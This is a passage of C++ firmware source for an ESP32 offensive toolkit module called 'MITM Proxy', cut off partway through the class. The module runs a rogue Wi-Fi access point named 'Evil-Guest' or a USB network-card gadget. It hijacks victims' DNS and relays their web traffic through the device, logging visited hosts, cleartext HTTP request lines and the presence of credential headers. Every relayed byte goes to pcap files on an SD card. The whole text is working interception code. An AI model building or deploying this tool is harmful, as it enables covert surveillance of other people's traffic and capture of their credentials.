#pragma once
// MITM Proxy - USB-gadget man-in-the-middle. The device enumerates to the host
// as a USB NCM network card (src/core/usb_ncm.*), hands it a DHCP lease whose
// gateway + DNS are the gadget, answers every DNS query with the gadget IP, and
// relays the host's HTTP(:80)/HTTPS(:443) connections to their real destination
// over the WiFi STA uplink (parsing Host: / TLS SNI to learn the target). This
// is the applicative relay half of V1's USB MITM (NAPT is gated in the
// precompiled lwIP, so the proxy works at the application layer, not L3).
//
// The old "net class not vendored in V2" stub is retired: NCM is compiled and
// wired in the m5stack:esp32 3.3.10 core (see usb_ncm.h). The passive L2 capture
// is still covered by Raw Sniff / HS-Deauth Sniff; the rogue-config half by
// Rogue DHCP + Switch DNS. This module adds the live USB relay.
//
// NEEDS a WiFi uplink (Connect to network first, or saved creds): without it the
// relay has nowhere to forward and only the DNS sinkhole answers. ORDERING: the
// USB interface must be added before the session's first USB.begin() -> enter
// from a fresh boot if a USB-HID / SD-on-USB module already ran this boot.
#include <Arduino.h>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <FS.h>
#include <new>
#include <cstring>
extern "C" {
#include "lwip/tcpip.h"
#include "lwip/priv/tcp_priv.h"   // tcp_tw_pcbs + tcp_abort: reap TIME_WAIT PCBs (V1 parity)
}
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/storage.h"
#include "../../core/theme.h"
#include "../../core/layout.h"
#include "../../core/usb_ncm.h"

namespace evil {

class MitmProxyModule : public Module {
 public:
  const char* name() const override { return "MITM Proxy"; }
  uint32_t    caps() const override { return CAP_USB_HOST | CAP_WIFI | CAP_SD; }
  uint16_t    heapBudgetK() const override { return 12; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);                 // uplink (reconnects saved creds)
    haveUplink_ = WiFi.localIP().toString() != "0.0.0.0";
    mode_ = MSEL; sel_ = 0; started_ = false;
    relays_ = dnsQ_ = 0; lastDraw_ = lastLog_ = 0;
    drawModeMenu(ctx.display);
    return true;
  }

  // ---- WiFi rogue-AP front-end (V1 mitm::run(): AP+STA, same relay engine) ----
  // Victims join the rogue AP (shared portal SSID); the ESP softAP DHCP hands them
  // this AP as gateway, the DNS sinkhole points everything at us, and the relay
  // forwards :80/:443 to the real host over the STA uplink. No NAPT (gated in the
  // precompiled lwIP): application-layer relay, exactly like V1.
  void startWifi(Display& d) {
    apA_ = 192; apB_ = 168; apC_ = 4; apD_ = 1;             // rogue-AP side IP (V1 192.168.4.1)
    String ssid = storage().cfgStr("portal_ssid", "Evil-Guest");
    if (ssid.isEmpty()) ssid = "Evil-Guest";
    String pass = storage().cfgStr("portal_pass", "");
    apChan_ = (WiFi.status() == WL_CONNECTED) ? WiFi.channel() : 1;
    if (apChan_ < 1 || apChan_ > 13) apChan_ = 1;
    WiFi.mode(WIFI_AP_STA);
    WiFi.setSleep(false);                                   // modem-sleep drops AP+STA
    IPAddress apip(apA_, apB_, apC_, apD_);
    WiFi.softAPConfig(apip, apip, IPAddress(255, 255, 255, 0));
    if (pass.length() >= 8) WiFi.softAP(ssid.c_str(), pass.c_str(), apChan_);
    else                    WiFi.softAP(ssid.c_str(), nullptr, apChan_);   // open if no WPA2 pass
    dns_.begin(53); http_.begin(); https_.begin();
    pcapOpen();
    logStart("wifi");
    started_ = true; mode_ = MWIFI;
    draw(d);
  }

  // ---- USB NCM gadget front-end (unchanged V2 path) --------------------------
  void startUsb(Display& d) {
    apA_ = 192; apB_ = 168; apC_ = 7; apD_ = 1;
    gadget_ = usbncm::begin(ip(192,168,7,1), ip(255,255,255,0), /*makeDefault=*/false);
    if (!gadget_) { drawUnavailable(d); return; }
    if (haveUplink_) usbncm::defaultToWifi();
    usbncm::dhcpStart(ip(192,168,7,2), ip(192,168,7,1), nullptr);
    dns_.begin(53); http_.begin(); https_.begin();
    pcapOpen();
    logStart("usb");
    if (storage().sdOk()) {
      storage().mkdirs("/evil/mitm");
      fs::File lf = storage().open("/evil/mitm/usbmitm.log", "a");
      if (lf) {
        lf.printf("=== USB MITM %lu wifi_status=%d ssid=%s ip=%s gw=%s dns=%s (gadget=.7.1 / STA=uplink) ===\n",
                  (unsigned long)millis(), (int)WiFi.status(), WiFi.SSID().c_str(),
                  WiFi.localIP().toString().c_str(), WiFi.gatewayIP().toString().c_str(),
                  WiFi.dnsIP().toString().c_str());
        lf.close();
      }
    }
    started_ = true; mode_ = MUSB;
    draw(d);
  }

  Tick loop(Context& ctx) override {
    if (!started_) {   // mode-select menu
      if (ctx.nav == Nav::BACK) return Tick::DONE;
      if (ctx.nav == Nav::UP)   { sel_ = (sel_ + 1) & 1; drawModeMenu(ctx.display); }
      if (ctx.nav == Nav::DOWN) { sel_ = (sel_ + 1) & 1; drawModeMenu(ctx.display); }
      if (ctx.nav == Nav::SELECT) { if (sel_ == 0) startWifi(ctx.display); else startUsb(ctx.display); }
      return Tick::CONTINUE;
    }
    if (ctx.nav == Nav::BACK) return Tick::DONE;
    if (mode_ == MUSB && !gadget_) return Tick::CONTINUE;
    haveUplink_ = (WiFi.status() == WL_CONNECTED);   // live: STA may finish reconnecting after enter()
    // AP+STA single radio: if the STA reassociates onto another channel, realign
    // the rogue AP or victims lose it (V1 run() channel-realign).
    if (mode_ == MWIFI && WiFi.status() == WL_CONNECTED) {
      int sc = WiFi.channel();
      if (sc >= 1 && sc <= 13 && sc != apChan_) {
        apChan_ = sc;
        String ssid = storage().cfgStr("portal_ssid", "Evil-Guest"); if (ssid.isEmpty()) ssid = "Evil-Guest";
        String pass = storage().cfgStr("portal_pass", "");
        if (pass.length() >= 8) WiFi.softAP(ssid.c_str(), pass.c_str(), apChan_);
        else                    WiFi.softAP(ssid.c_str(), nullptr, apChan_);
      }
    }
    dnsPoll();
    acceptNew();        // admit new victim connections into free relay slots
    pumpSessions();     // advance every active relay one non-blocking step (concurrent fan-out)
    if (millis() - lastTw_ > 1500) { lastTw_ = millis(); flushTimeWait(); }   // keep the 16-PCB pool from clogging with TIME_WAIT (V1 parity)
    uint32_t now = millis();
    if (now - lastLog_ > 5000) {                      // periodic diag line -> SD (V1 usbmitm.log)
      lastLog_ = now;
      if (storage().sdOk()) {
        fs::File lf = storage().open("/evil/mitm/usbmitm.log", "a");
        if (lf) {
          lf.printf("t=%lu wifi=%d leases=%lu dns=%lu relays=%lu act=%d\n",
                    (unsigned long)(now / 1000), (int)WiFi.status(),
                    (unsigned long)usbncm::dhcpLeases(), (unsigned long)dnsQ_,
                    (unsigned long)relays_, activeSessions());
          lf.close();
        }
      }
    }
    if (now - lastDraw_ > 300) { draw(ctx.display); lastDraw_ = now; }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    for (int i = 0; i < MITM_MAX; i++) sessFree(sess_[i]);   // close any in-flight relays
    if (started_) {
      dns_.stop(); http_.stop(); https_.stop();
      if (mode_ == MUSB && gadget_) usbncm::dhcpStop();
      if (mode_ == MWIFI) WiFi.softAPdisconnect(true);        // drop the rogue AP; STA link restored by release()
    }
    pcapClose();
    if (logf_) { logf_.flush(); logf_.close(); }
    logFree();
    radio().release();
    // NCM endpoint persists until reboot (TinyUSB gadget, like SD on USB).
  }

 private:
  static uint32_t ip(uint8_t a, uint8_t b, uint8_t c, uint8_t d) {
    return ((uint32_t)a << 24) | ((uint32_t)b << 16) | ((uint32_t)c << 8) | d;
  }

  // ---- DNS sinkhole: A/ANY -> gadget IP, AAAA/HTTPS -> empty NOERROR ---------
  void dnsPoll() {
    int sz = dns_.parsePacket();
    if (sz <= 12 || sz > 512) { if (sz > 0) dns_.flush(); return; }
    uint8_t buf[512];
    int n = dns_.read(buf, sizeof buf); if (n < 12) return;
    IPAddress cli = dns_.remoteIP(); uint16_t cport = dns_.remotePort();
    if (pcapOn_) pcapUdp(cli, IPAddress(apA_,apB_,apC_,apD_), cport, 53, buf, n);   // log the DNS query (victim -> us)
    String qname; int p = 12;
    while (p < n && buf[p] != 0) {
      int len = buf[p++]; if (len <= 0 || p + len > n) break;
      if (qname.length()) qname += '.';
      for (int i = 0; i < len; i++) qname += (char)buf[p + i];
      p += len;
    }
    dnsQ_++;
    int qtype = (p + 2 < n) ? ((buf[p + 1] << 8) | buf[p + 2]) : 1;
    if (qname.length()) logln(String("DNS ") + qname + (qtype == 28 ? " AAAA" : qtype == 65 ? " HTTPS" : qtype == 1 ? "" : (" t" + String(qtype))));
    int qend = p + 1 + 4; if (qend > n) qend = n;
    buf[2] = 0x81; buf[3] = 0x80;              // response, RA, NOERROR
    buf[6] = buf[7] = 0;                        // ANCOUNT
    buf[8] = buf[9] = buf[10] = buf[11] = 0;
    int o = qend;
    if (qtype == 1 || qtype == 255) {           // A / ANY -> us; others empty
      buf[7] = 0x01;
      uint8_t ans[] = { 0xC0, 0x0C, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x3C,
                        0x00, 0x04, apA_, apB_, apC_, apD_ };
      if (o + (int)sizeof(ans) <= (int)sizeof buf) { memcpy(buf + o, ans, sizeof ans); o += sizeof ans; }
    }
    dns_.beginPacket(dns_.remoteIP(), dns_.remotePort());
    dns_.write(buf, o);
    dns_.endPacket();
    if (pcapOn_) pcapUdp(IPAddress(apA_,apB_,apC_,apD_), cli, 53, cport, buf, o);   // log the DNS response (us -> victim)
  }

  // ---- TLS ClientHello SNI (host) -------------------------------------------
  static bool tlsSni(const uint8_t* b, int n, char* out, int outsz) {
    if (n < 45 || b[0] != 0x16) return false;
    int p = 5; if (p + 4 > n || b[p] != 0x01) return false;
    p += 4; p += 2 + 32; if (p >= n) return false;
    int sid = b[p++]; p += sid; if (p + 2 > n) return false;
    int cs = (b[p] << 8) | b[p + 1]; p += 2 + cs; if (p >= n) return false;
    int cm = b[p++]; p += cm; if (p + 2 > n) return false;
    int extlen = (b[p] << 8) | b[p + 1]; p += 2;
    int end = p + extlen; if (end > n) end = n;
    while (p + 4 <= end) {
      int et = (b[p] << 8) | b[p + 1];
      int el = (b[p + 2] << 8) | b[p + 3]; p += 4;
      if (et == 0x0000) {
        int sp = p + 2;
        if (sp + 3 <= end && b[sp] == 0x00) {
          int hl = (b[sp + 1] << 8) | b[sp + 2]; sp += 3;
          if (sp + hl <= n && hl < outsz) { int i; for (i = 0; i < hl; i++) out[i] = (char)b[sp + i]; out[i] = 0; return hl > 0; }
        }
      }
      p += el;
    }
    return false;
  }
  static bool crlfcrlf(const uint8_t* b, int n) {
    for (int i = 0; i + 3 < n; i++) if (b[i] == '\r' && b[i + 1] == '\n' && b[i + 2] == '\r' && b[i + 3] == '\n') return true;
    return false;
  }

  // ---- cooperative multi-session relay (V1's 5-task pool, done the V2 way) ----------
  // V1 spawned MITM_MAX FreeRTOS relay tasks so a page's many connections relayed at once.
  // V2's loop() is cooperative, so we keep a small pool of NON-BLOCKING sessions instead:
  // still single-threaded (no mutex, no WiFiClient-across-tasks hazard, no concurrent-SD
  // pcap corruption) yet several victim connections are relayed concurrently. Only the
  // per-connection upstream connect briefly blocks (once per accept), not the whole page.
  static constexpr int HEAD = 1600, BUF = 1460, MITM_MAX = 4;
  struct Session {
    WiFiClient down, up;
    uint16_t port = 0;
    uint8_t  st = 0;                 // 0 free, 1 reading head, 2 relaying
    uint8_t* head = nullptr; int hn = 0; uint32_t t0 = 0;
    uint8_t* buf = nullptr; uint32_t last = 0;
    IPAddress vip, hip; uint16_t vport = 0, hport = 0;
    uint32_t cseq = 0, sseq = 0;
  };
  Session sess_[MITM_MAX];
  int activeSessions() { int n = 0; for (int i = 0; i < MITM_MAX; i++) if (sess_[i].st) n++; return n; }

  void sessFree(Session& s) {
    if (s.head) { free(s.head); s.head = nullptr; }
    if (s.buf)  { free(s.buf);  s.buf = nullptr; }
    s.up.stop(); s.down.stop(); s.st = 0; s.hn = 0;
  }

  // Admit at most one new victim connection per tick into a free slot (bounds the single
  // blocking step - the upstream connect - to once per tick).
  void acceptNew() {
    int slot = -1; for (int i = 0; i < MITM_MAX; i++) if (!sess_[i].st) { slot = i; break; }
    if (slot < 0) return;                        // pool full: drain existing relays first
    WiFiClient c; uint16_t port = 0;
    WiFiClient h = http_.available();  if (h) { c = h; port = 80; }
    else { WiFiClient s = https_.available(); if (s) { c = s; port = 443; } }
    if (!port) return;
    Session& s = sess_[slot];
    s.down = c; s.port = port; s.st = 1; s.hn = 0; s.t0 = s.last = millis();
    s.head = (uint8_t*)malloc(HEAD + 1);
    if (!s.head) { s.down.stop(); s.st = 0; return; }
    s.down.setTimeout(3);
  }

  // Non-blocking head read; once the request head is complete (or times out), parse the
  // target, connect upstream, replay the head, and advance to the relay state.
  void stepHead(Session& s) {
    while (s.down.available() && s.hn < HEAD) s.head[s.hn++] = (uint8_t)s.down.read();
    bool done = false;
    if (s.port == 80) done = (s.hn >= 4 && crlfcrlf(s.head, s.hn));
    else if (s.hn >= 5) { int rec = (((int)s.head[3] << 8) | s.head[4]) + 5; done = (s.hn >= rec); }
    if (!done && s.hn < HEAD && millis() - s.t0 < 1500) return;
    s.head[s.hn] = 0;
    char host[128] = ""; uint16_t dport = s.port;
    if (s.port == 80) {
      char* hp = strstr((char*)s.head, "Host:"); if (!hp) hp = strstr((char*)s.head, "host:");
      if (hp) { hp += 5; while (*hp == ' ') hp++; int i = 0; while (*hp && *hp != '\r' && *hp != '\n' && i < 127) host[i++] = *hp++; host[i] = 0; }
      char req[48] = ""; for (int i = 0; i < 47 && s.head[i] && s.head[i] != '\r' && s.head[i] != '\n'; i++) req[i] = (char)s.head[i];
      logln(String("HTTP ") + host + " " + req);                             // host + request line (clear text)
      if (strstr((char*)s.head, "Authorization:")) logln(String("  AUTH ") + host);   // credential header seen
    } else {
      tlsSni(s.head, s.hn, host, sizeof host);
      logln(String("TLS  ") + (host[0] ? host : "?"));                       // SNI host (ciphertext beyond this)
    }
    char* colon = strchr(host, ':'); if (colon) { dport = (uint16_t)atoi(colon + 1); *colon = 0; }
    if (!host[0] || !haveUplink_) { sessFree(s); return; }
    uint32_t rip = resolveCached(host);                                      // cached resolve: skip repeat blocking DNS (V1 resolve_cached)
    if (!rip) { logln(String("DNS? ") + host); sessFree(s); return; }
    if (!s.up.connect(IPAddress(rip), dport ? dport : s.port, 2000)) { logln(String("FAIL ") + host); sessFree(s); return; }   // bounded connect by cached IP
    s.up.setNoDelay(true); s.down.setNoDelay(true); s.up.setTimeout(3);
    relays_++;
    s.vip = s.down.remoteIP(); s.vport = s.down.remotePort();
    s.hip = s.up.remoteIP();   s.hport = dport ? dport : s.port;
    s.cseq = 1000; s.sseq = 2000;
    if (pcapOn_) {
      pcapSeg(s.vip, s.hip, s.vport, s.hport, s.cseq, 0,            0x02, nullptr, 0);   // SYN
      pcapSeg(s.hip, s.vip, s.hport, s.vport, s.sseq, s.cseq + 1,   0x12, nullptr, 0);   // SYN-ACK
      pcapSeg(s.vip, s.hip, s.vport, s.hport, s.cseq + 1, s.sseq+1, 0x10, nullptr, 0);   // ACK
      s.cseq++; s.sseq++;
    }
    if (s.hn > 0) { s.up.write(s.head, s.hn); if (pcapOn_) { pcapSeg(s.vip, s.hip, s.vport, s.hport, s.cseq, s.sseq, 0x18, s.head, s.hn); s.cseq += s.hn; } }
    free(s.head); s.head = nullptr;
    s.buf = (uint8_t*)malloc(BUF);
    if (!s.buf) { sessFree(s); return; }
    s.last = millis(); s.st = 2;
  }

  // One non-blocking relay step; returns false when the session should be closed.
  bool stepRelay(Session& s) {
    bool moved = false; int a, r;
    while ((a = s.down.available()) > 0) { r = s.down.read(s.buf, a > BUF ? BUF : a); if (r > 0) { s.up.write(s.buf, r); if (pcapOn_) { pcapSeg(s.vip, s.hip, s.vport, s.hport, s.cseq, s.sseq, 0x18, s.buf, r); s.cseq += r; } moved = true; } else break; }
    while ((a = s.up.available()) > 0)   { r = s.up.read(s.buf, a > BUF ? BUF : a);   if (r > 0) { s.down.write(s.buf, r); if (pcapOn_) { pcapSeg(s.hip, s.vip, s.hport, s.vport, s.sseq, s.cseq, 0x18, s.buf, r); s.sseq += r; } moved = true; } else break; }
    if (moved) s.last = millis();
    if (ESP.getFreeHeap() < 16000) return false;                 // heap safety valve
    if (millis() - s.last > 1500) return false;                  // idle: free the slot fast
    if (!s.down.connected() && !s.down.available() && !s.up.available()) return false;
    return true;
  }

  void pumpSessions() {
    for (int i = 0; i < MITM_MAX; i++) {
      Session& s = sess_[i];
      if (s.st == 1) stepHead(s);
      if (s.st == 2 && !stepRelay(s)) {
        if (pcapOn_) {
          pcapSeg(s.vip, s.hip, s.vport, s.hport, s.cseq, s.sseq, 0x11, nullptr, 0);         // FIN-ACK
          pcapSeg(s.hip, s.vip, s.hport, s.vport, s.sseq, s.cseq + 1, 0x11, nullptr, 0);
        }
        sessFree(s);                                             // prompt close -> fewer TIME_WAIT PCBs
      }
    }
  }

  // ---- live PCAP capture to SD ----------------------------------------------
  // We do not sniff at L2; we rebuild synthetic Ethernet/IPv4/TCP (and UDP for
  // DNS) headers around the bytes we relay, so Wireshark reassembles each
  // victim<->host stream. LINKTYPE_ETHERNET (1). Single-threaded (the relay runs
  // inline in loop()), so no mutex is needed, unlike the V1 task-pool build.
  void pcapOpen() {
    if (!storage().sdOk()) { pcapOn_ = false; return; }
    storage().mkdirs("/evil/mitm");
    char path[48]; snprintf(path, sizeof path, "/evil/mitm/cap_%lu.pcap", (unsigned long)millis());
    pcap_ = storage().open(path, "w");
    if (!pcap_) { pcapOn_ = false; return; }
    const uint8_t gh[24] = {0xd4,0xc3,0xb2,0xa1, 0x02,0x00,0x04,0x00,
                            0,0,0,0, 0,0,0,0, 0xff,0xff,0,0, 0x01,0,0,0};  // magic, v2.4, snap 65535, LINKTYPE_ETHERNET
    pcap_.write(gh, 24); pcap_.flush();
    pcapOn_ = true; pcapBytes_ = 0;
  }
  // one synthetic TCP segment (data may be null for a handshake/FIN segment)
  void pcapSeg(IPAddress sip, IPAddress dip, uint16_t sport, uint16_t dpt,
               uint32_t seq, uint32_t ack, uint8_t flags, const uint8_t* data, uint16_t dlen) {
    if (!pcapOn_) return;
    uint8_t h[54];
    const uint8_t ms[6] = {0x02,0,0,0,0,0x01}, md[6] = {0x02,0,0,0,0,0x02};
    memcpy(h, md, 6); memcpy(h + 6, ms, 6); h[12] = 0x08; h[13] = 0x00;        // Ethernet, IPv4
    uint8_t* ip = h + 14; uint16_t tot = 40 + dlen;
    ip[0] = 0x45; ip[1] = 0; ip[2] = tot >> 8; ip[3] = tot & 0xff;
    ip[4] = ip[5] = 0; ip[6] = 0x40; ip[7] = 0; ip[8] = 64; ip[9] = 6; ip[10] = ip[11] = 0;
    ip[12] = sip[0]; ip[13] = sip[1]; ip[14] = sip[2]; ip[15] = sip[3];
    ip[16] = dip[0]; ip[17] = dip[1]; ip[18] = dip[2]; ip[19] = dip[3];
    uint8_t* t = h + 34;
    t[0] = sport >> 8; t[1] = sport; t[2] = dpt >> 8; t[3] = dpt;
    t[4] = seq >> 24; t[5] = seq >> 16; t[6] = seq >> 8; t[7] = seq;
    t[8] = ack >> 24; t[9] = ack >> 16; t[10] = ack >> 8; t[11] = ack;
    t[12] = 0x50; t[13] = flags; t[14] = 0xff; t[15] = 0xff; t[16] = t[17] = t[18] = t[19] = 0;
    uint32_t caplen = 54 + dlen, sec = millis() / 1000, usec = (millis() % 1000) * 1000;
    uint8_t rh[16]; memcpy(rh, &sec, 4); memcpy(rh + 4, &usec, 4); memcpy(rh + 8, &caplen, 4); memcpy(rh + 12, &caplen, 4);
    pcap_.write(rh, 16); pcap_.write(h, 54); if (dlen) pcap_.write(data, dlen);
    pcapBytes_ += caplen + 16;
  }
  // one synthetic UDP packet (used to log the DNS query/response into the pcap)
  void pcapUdp(IPAddress sip, IPAddress dip, uint16_t sport, uint16_t dpt,
               const uint8_t* data, uint16_t dlen) {
    if (!pcapOn_) return;
    uint8_t h[42];
    const uint8_t ms[6] = {0x02,0,0,0,0,0x01}, md[6] = {0x02,0,0,0,0,0x02};
    memcpy(h, md, 6); memcpy(h + 6, ms, 6); h[12] = 0x08; h[13] = 0x00;        // Ethernet, IPv4
    uint8_t* ip = h + 14; uint16_t tot = 28 + dlen;
    ip[0] = 0x45; ip[1] = 0; ip[2] = tot >> 8; ip[3] = tot & 0xff;
    ip[4] = ip[5] = 0; ip[6] = 0x40; ip[7] = 0; ip[8] = 64; ip[9] = 17; ip[10] = ip[11] = 0;  // proto 17 = UDP
    ip[12] = sip[0]; ip[13] = sip[1]; ip[14] = sip[2]; ip[15] = sip[3];
    ip[16] = dip[0]; ip[17] = dip[1]; ip[18] = dip[2]; ip[19] = dip[3];
    uint8_t* u = h + 34; uint16_t ul = 8 + dlen;
    u[0] = sport >> 8; u[1] = sport; u[2] = dpt >> 8; u[3] = dpt;
    u[4] = ul >> 8; u[5] = ul; u[6] = u[7] = 0;                                // length, checksum 0
    uint32_t caplen = 42 + dlen, sec = millis() / 1000, usec = (millis() % 1000) * 1000;
    uint8_t rh[16]; memcpy(rh, &sec, 4); memcpy(rh + 4, &usec, 4); memcpy(rh + 8, &caplen, 4); memcpy(rh + 12, &caplen, 4);
    pcap_.write(rh, 16); pcap_.write(h, 42); if (dlen) pcap_.write(data, dlen);
    pcapBytes_ += caplen + 16;
  }
  void pcapClose() { if (!pcapOn_) return; pcapOn_ = false; pcap_.flush(); pcap_.close(); }

  // ---- live traffic log ring (V1 g_log + draw_status): DNS qnames, HTTP host +
  // request line, "AUTH" credential markers, TLS SNI. Single-threaded, no mutex. -
  bool logAlloc() { if (!log_) log_ = new (std::nothrow) String[LOG_N]; logHead_ = logCount_ = 0; return log_ != nullptr; }
  void logFree()  { if (log_) { delete[] log_; log_ = nullptr; } }
  void logln(const String& s) {
    if (log_) { log_[logHead_] = s; logHead_ = (logHead_ + 1) % LOG_N; if (logCount_ < LOG_N) logCount_++; }
    if (logf_) logf_.println(s);       // stream the full session log to SD (the ring is only the on-screen tail)
  }
  void logStart(const char* tag) {
    logAlloc();
    if (storage().sdOk()) {
      storage().mkdirs("/evil/mitm");
      logf_ = storage().open("/evil/mitm/session.log", "a");
      if (logf_) logf_.printf("=== MITM %s %lu ===\n", tag, (unsigned long)millis());
    }
  }

  // ---- host -> IP cache: skip the blocking per-connection DNS on repeat hosts
  // (V1 resolve_cached). Blocks once per miss, instant on a hit. ---------------
  uint32_t resolveCached(const char* host) {
    uint32_t now = millis();
    for (int i = 0; i < DNS_N; i++)
      if (dnsC_[i].name[0] && now - dnsC_[i].ts < DNS_TTL && !strcmp(dnsC_[i].name, host)) return dnsC_[i].ip;
    IPAddress ip;
    if (!WiFi.hostByName(host, ip)) return 0;        // blocking, but only on a miss
    uint32_t v = (uint32_t)ip;
    int slot = 0; uint32_t oldest = 0xffffffffUL;
    for (int i = 0; i < DNS_N; i++) { if (!dnsC_[i].name[0]) { slot = i; break; } if (dnsC_[i].ts < oldest) { oldest = dnsC_[i].ts; slot = i; } }
    strncpy(dnsC_[slot].name, host, sizeof(dnsC_[slot].name) - 1); dnsC_[slot].name[sizeof(dnsC_[slot].name) - 1] = 0;
    dnsC_[slot].ip = v; dnsC_[slot].ts = now;
    return v;
  }

  // ---- reclaim TCP PCBs stuck in TIME_WAIT (V1 tw_flush_cb): the lwIP pool is
  // only ~16 PCBs and keep-alive churn wedges accept()/connect() after a few
  // pages. SO_LINGER is not compiled, so abort the TIME_WAIT PCBs from the tcpip
  // thread; only force-reap half-closed ones under real pool pressure. ---------
  static void twFlushCb(void*) {
    struct tcp_pcb* p = tcp_tw_pcbs;
    while (p) { struct tcp_pcb* next = p->next; tcp_abort(p); p = next; }
    int act = 0;
    for (struct tcp_pcb* q = tcp_active_pcbs; q; q = q->next) act++;
    if (act < 11) return;                       // headroom left: do not RST keep-alives
    p = tcp_active_pcbs;
    while (p) { struct tcp_pcb* next = p->next;
      if (p->state == FIN_WAIT_2 || p->state == LAST_ACK || p->state == CLOSING) tcp_abort(p);
      p = next; }
  }
  void flushTimeWait() { tcpip_callback(twFlushCb, nullptr); }

  // ---- UI --------------------------------------------------------------------
  // Mirrors V1's USB-gadget status screen (src/mitm_proxy.h runUsbGadget, the
  // ino lines 691-708): a themed top bar, live WiFi line, DHCP victim leases,
  // DNS query + relay counters, pcap size, and a themed bottom bar. All text is
  // size 1, same x/y and colors as V1. (V1 drew "`=quit (reboot normal)" because
  // exiting the gadget rebooted; V2's NCM gadget is retired without a reboot, so
  // the bar says "`=quit" with no false reboot claim - see the skipped notes.)
  void draw(Display& d) {
    Theme& t = theme();
    bool up = (WiFi.status() == WL_CONNECTED);
    char line[40];
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d,13), t.menuSelBg);
    d.setText(t.menuTextFocus, t.menuSelBg, lay::body(d));
    d.text(lay::px(d,3), lay::px(d,3), mode_ == MWIFI ? "WiFi MITM  rogue AP .4.1" : "USB MITM  gadget .7.1");
    int y = lay::px(d,17);
    d.setText(up ? color::Green : color::Red, color::Black, lay::body(d));
    if (up) { snprintf(line, sizeof line, "uplink %.9s %s", WiFi.SSID().c_str(), WiFi.localIP().toString().c_str()); d.text(lay::px(d,4), y, line); }
    else    { d.text(lay::px(d,4), y, "uplink connecting..."); }
    y += d.fontHeight() + lay::px(d,5);
    if (mode_ == MWIFI) {
      int cl = WiFi.softAPgetStationNum();
      d.setText(cl ? color::Green : color::DarkGray, color::Black, lay::body(d));
      snprintf(line, sizeof line, "AP victims (clients): %d", cl);
    } else {
      d.setText(usbncm::dhcpLeases() ? color::Green : color::DarkGray, color::Black, lay::body(d));
      snprintf(line, sizeof line, "DHCP victim leases: %lu", (unsigned long)usbncm::dhcpLeases());
    }
    d.text(lay::px(d,4), y, line); y += d.fontHeight() + lay::px(d,5);
    d.setText(color::White, color::Black, lay::body(d));
    snprintf(line, sizeof line, "DNS  queries: %lu", (unsigned long)dnsQ_);
    d.text(lay::px(d,4), y, line); y += d.fontHeight() + lay::px(d,5);
    snprintf(line, sizeof line, "Relay total:%lu act:%d", (unsigned long)relays_, activeSessions());
    d.text(lay::px(d,4), y, line); y += d.fontHeight() + lay::px(d,5);
    d.setText(color::Cyan, color::Black, lay::body(d));
    if (pcapOn_) snprintf(line, sizeof line, "pcap %.1f KB -> SD", pcapBytes_ / 1024.0);
    else         snprintf(line, sizeof line, "pcap: no SD");
    d.text(lay::px(d,4), y, line); y += d.fontHeight() + lay::px(d,4);
    // live intercepted-traffic log (V1 draw_status last-N lines: DNS/HTTP host + creds/SNI)
    if (log_) {
      d.setText(t.menuTextUnfoc, color::Black, lay::body(d));
      int lp = d.fontHeight() + lay::px(d,2);
      for (int i = 0; i < 4 && i < logCount_; i++) {
        int idx = (logHead_ - 1 - i + LOG_N * 2) % LOG_N;
        char lb[44]; snprintf(lb, sizeof lb, "%.*s", lay::fit(40, d.width() / 6), log_[idx].c_str());
        d.text(lay::px(d,4), y + i * lp, lb);
      }
    }
    d.fillRect(0, d.height() - lay::px(d,11), d.width(), lay::px(d,11), t.menuSelBg);
    d.setText(t.menuTextUnfoc, t.menuSelBg, lay::body(d));
    d.text(lay::px(d,3), d.height() - lay::px(d,9), "`=quit");
    d.flush();
  }

  // Mode picker (V1 menu(): WiFi rogue-AP MITM is the primary, USB gadget second).
  void drawModeMenu(Display& d) {
    Theme& t = theme();
    String ssid = storage().cfgStr("portal_ssid", "Evil-Guest"); if (ssid.isEmpty()) ssid = "Evil-Guest";
    char line[48];
    d.clear(color::Black);
    d.fillRect(0, 0, d.width(), lay::px(d,13), t.menuSelBg);
    d.setText(t.menuTextFocus, t.menuSelBg, lay::body(d));
    d.text(lay::px(d,3), lay::px(d,3), "MITM Proxy");
    const char* it[2] = { "WiFi MITM (rogue AP)", "USB MITM (gadget)" };
    int rowStep = d.fontHeight() + lay::px(d,8);
    for (int i = 0; i < 2; i++) {
      int y = lay::px(d,22) + i * rowStep;
      bool s = (i == sel_);
      if (s) { d.fillRect(0, y - lay::px(d,2), d.width(), lay::px(d,15), t.menuSelBg); d.setText(t.menuTextFocus, t.menuSelBg, lay::body(d)); }
      else    d.setText(t.menuTextUnfoc, color::Black, lay::body(d));
      d.text(lay::px(d,8), y, it[i]);
    }
    d.setText(color::Cyan, color::Black, lay::body(d));
    snprintf(line, sizeof line, "rogue SSID: %.*s", lay::fit(16, d.width() / 6 - 12), ssid.c_str());
    d.text(lay::px(d,6), lay::px(d,62), line);
    d.setText(color::Gray, color::Black, lay::body(d));
    d.text(lay::px(d,6), lay::px(d,78), haveUplink_ ? "uplink: ready" : "uplink: connect to net first");
    d.text(lay::px(d,6), lay::px(d,92), "set SSID via 'Set SSID'/Probe");
    d.fillRect(0, d.height() - lay::px(d,11), d.width(), lay::px(d,11), t.menuSelBg);
    d.setText(t.menuTextUnfoc, t.menuSelBg, lay::body(d));
    d.text(lay::px(d,3), d.height() - lay::px(d,9), "ENTER start  `=back");
    d.flush();
  }

  void drawUnavailable(Display& d) {
    d.clear(color::Black);
    d.setText(color::Orange, color::Black, lay::title(d)); d.text(lay::px(d,6), lay::px(d,8), "MITM Proxy");
    d.setText(color::Yellow, color::Black, lay::body(d));
    d.text(lay::px(d,6), lay::px(d,34), "USB NCM gadget unavailable.");
    d.setText(color::White, color::Black, lay::body(d));
    d.text(lay::px(d,6), lay::px(d,54), "Enter from a FRESH boot,");
    d.text(lay::px(d,6), lay::px(d,66), "board with USB-OTG.");
    d.setText(color::Gray, color::Black, lay::body(d));
    d.text(lay::px(d,6), lay::px(d,86), "Rogue DHCP + Switch DNS");
    d.text(lay::px(d,6), lay::px(d,98), "cover the rogue-config half.");
    d.setText(color::DarkGray, color::Black, lay::body(d));
    d.text(lay::px(d,6), d.height() - lay::px(d,12), "` back");
    d.flush();
  }

  bool       gadget_ = false, haveUplink_ = false;
  WiFiUDP    dns_;
  WiFiServer http_{80};
